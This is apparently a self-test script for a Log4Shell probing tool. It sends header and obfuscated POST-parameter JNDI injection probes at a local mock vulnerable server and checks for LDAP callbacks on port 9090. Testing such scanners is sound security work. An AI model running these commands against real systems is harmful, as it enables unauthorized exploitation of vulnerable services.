#!/usr/bin/env bash
# t05 self-test: dry-run (must send nothing) then a live probe against the
# mock vulnerable app, which callbacks the listener on 9090.
set -u
cd "$(dirname "$0")"
ROOT="$(cd .. && pwd)"
SELF="$(pwd)"
TMP="$ROOT/demo/_run"
rm -rf "$TMP"; mkdir -p "$TMP"
APP_PORT=8081
LOG="$TMP/server.log"

echo "== 1) dry-run (expect: request printed, nothing sent) =="
python3 -I -u "$ROOT/log4shell.py" --url "http://127.0.0.1:$APP_PORT/api/echo" \
    --vector header --header-name X-Api-Version --callback-port 9090 --dry-run
DRY_RC=$?
echo "dry-run rc=$DRY_RC"
if [ "$DRY_RC" -ne 0 ]; then echo "FAIL: dry-run"; exit 1; fi

python3 -I -u "$SELF/vulnerable_server.py" "$APP_PORT" >"$LOG" 2>&1 &
SRV=$!
trap 'kill "$SRV" 2>/dev/null' EXIT
for _ in $(seq 1 50); do
    curl -s -o /dev/null "http://127.0.0.1:$APP_PORT/" && break
    sleep 0.1
done

echo "== 2) header vector (expect: LDAP bind callback on 9090, rc=0) =="
python3 -I -u "$ROOT/log4shell.py" --url "http://127.0.0.1:$APP_PORT/api/echo" \
    --vector header --header-name X-Api-Version --callback-port 9090 \
    --listen-timeout 10 --save-callbacks "$TMP/header.jsonl"
H_RC=$?
echo "header rc=$H_RC"

echo "== 3) param vector, obfuscated, POST (expect: callback, rc=0) =="
python3 -I -u "$ROOT/log4shell.py" --url "http://127.0.0.1:$APP_PORT/search" \
    --vector param --param q --method POST --obfuscate lower \
    --callback-port 9090 --listen-timeout 10 --save-callbacks "$TMP/param.jsonl"
P_RC=$?

echo "== server log =="
cat "$LOG"
echo "== callback events (header.jsonl) =="
cat "$TMP/header.jsonl" 2>/dev/null
echo "== callback events (param.jsonl) =="
cat "$TMP/param.jsonl" 2>/dev/null

if [ "$H_RC" -eq 0 ] && [ "$P_RC" -eq 0 ]; then
    echo "PASS: dry-run silent + header & param injections produced callbacks"
    exit 0
fi
echo "FAIL: header rc=$H_RC param rc=$P_RC"
exit 1
